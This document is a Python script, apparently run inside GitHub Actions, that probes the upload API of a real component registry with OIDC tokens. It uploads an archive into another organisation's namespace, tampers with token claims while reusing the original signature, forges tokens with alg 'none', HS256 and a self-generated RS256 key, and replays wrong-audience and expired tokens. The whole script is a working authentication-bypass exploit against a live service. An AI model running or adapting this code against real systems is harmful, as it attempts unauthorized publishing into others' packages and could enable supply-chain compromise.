import base64
import glob
import hashlib
import hmac
import json
import os
import sys
import time

import requests

API = 'https://components.espressif.com'
AUD = API


def archive():
    found = sorted(glob.glob('*.tgz') + glob.glob('dist/*.tgz'))
    return found[0]


ARCH = archive()


def get_token(aud=AUD):
    base = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL']
    rt = os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']
    r = requests.get(base, params={'audience': aud},
                     headers={'Authorization': 'Bearer ' + rt}, timeout=30)
    r.raise_for_status()
    return r.json()['value']


def b64d(s):
    return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b'=').decode()


def up(tok, ns, name, label):
    with open(ARCH, 'rb') as f:
        r = requests.post(f'{API}/api/components/{ns}/{name}/versions',
                          headers={'Authorization': 'Bearer ' + tok},
                          files={'file': (os.path.basename(ARCH), f, 'application/octet-stream')},
                          timeout=180)
    print(f'### {label} [{ns}/{name}] -> {r.status_code}\n{r.text[:700]}\n', flush=True)
    if r.status_code in (200, 201):
        try:
            jid = r.json().get('job_id')
            time.sleep(6)
            t = requests.get(f'{API}/api/tasks/{jid}', timeout=30)
            print(f'### {label} task -> {t.status_code}\n{t.text[:500]}\n', flush=True)
        except Exception as e:  # noqa: BLE001
            print('task err', e, flush=True)
    return r


def forge(alg, claims, kid=None):
    hdr = {'typ': 'JWT', 'alg': alg}
    if kid:
        hdr['kid'] = kid
    h = b64e(json.dumps(hdr, separators=(',', ':')).encode())
    p = b64e(json.dumps(claims, separators=(',', ':')).encode())
    si = (h + '.' + p).encode()
    if alg == 'none':
        sig = ''
    elif alg == 'HS256':
        sig = b64e(hmac.new(b'h40-not-github', si, hashlib.sha256).digest())
    else:
        from cryptography.hazmat.primitives import hashes
        from cryptography.hazmat.primitives.asymmetric import padding, rsa
        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        sig = b64e(key.sign(si, padding.PKCS1v15(), hashes.SHA256()))
    return h + '.' + p + '.' + sig


def base_claims():
    now = int(time.time())
    return {
        'iss': 'https://token.actions.githubusercontent.com',
        'aud': AUD,
        'sub': 'repo:elang19-alt/h40-oidc:ref:refs/heads/main',
        'repository': 'elang19-alt/h40-oidc',
        'repository_owner': 'elang19-alt',
        'workflow': 'h40 oidc probe',
        'workflow_ref': 'elang19-alt/h40-oidc/.github/workflows/upload.yml@refs/heads/main',
        'job_workflow_ref': 'elang19-alt/h40-oidc/.github/workflows/upload.yml@refs/heads/main',
        'ref': 'refs/heads/main',
        'ref_type': 'branch',
        'event_name': 'workflow_dispatch',
        'iat': now, 'nbf': now, 'exp': now + 600,
        'jti': 'h40-forged',
    }


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else 'full'
    print('### archive', ARCH, os.path.getsize(ARCH), flush=True)
    real = get_token()
    hdr = json.loads(b64d(real.split('.')[0]))
    pay = json.loads(b64d(real.split('.')[1]))
    print('### real header', json.dumps(hdr), flush=True)
    print('### real claims', json.dumps(pay, sort_keys=True), flush=True)
    parts = real.split('.')

    if mode == 'other':
        print('### running from other.yml', flush=True)
        up(real, 'elang19-alt', 'h40p7', 'other-workflow')
        return

    up(real, 'elang19-alt', 'h40probe', 'control')
    up(real, 'espressif', 'mdns', 'foreign-existing')
    up(real, 'espressif', 'h40-no-such-component', 'foreign-new')

    p2 = dict(pay)
    p2['repository'] = 'espressif/mdns'
    p2['sub'] = 'repo:espressif/mdns:ref:refs/heads/main'
    p2['workflow_ref'] = 'espressif/mdns/.github/workflows/x.yml@refs/heads/main'
    p2['job_workflow_ref'] = p2['workflow_ref']
    tam = parts[0] + '.' + b64e(json.dumps(p2, separators=(',', ':')).encode()) + '.' + parts[2]
    up(tam, 'elang19-alt', 'h40p2', 'tampered-repo-origsig')

    p3 = dict(pay)
    p3['exp'] = pay['exp'] + 86400
    tam2 = parts[0] + '.' + b64e(json.dumps(p3, separators=(',', ':')).encode()) + '.' + parts[2]
    up(tam2, 'elang19-alt', 'h40p3', 'tampered-exp-origsig')

    up(forge('none', base_claims()), 'elang19-alt', 'h40p4', 'forged-alg-none')
    up(forge('HS256', base_claims()), 'elang19-alt', 'h40p4', 'forged-hs256')
    up(forge('RS256', base_claims(), 'h40-kid'), 'elang19-alt', 'h40p5', 'forged-rs256')

    wrong = get_token('https://example.com')
    wpay = json.loads(b64d(wrong.split('.')[1]))
    print('### wrong-aud claims', json.dumps(wpay, sort_keys=True), flush=True)
    up(wrong, 'elang19-alt', 'h40p5', 'real-wrong-aud')

    exp = get_token()
    print('### sleeping 330s for the token to expire', flush=True)
    time.sleep(330)
    up(exp, 'elang19-alt', 'h40p6', 'real-expired')


if __name__ == '__main__':
    main()
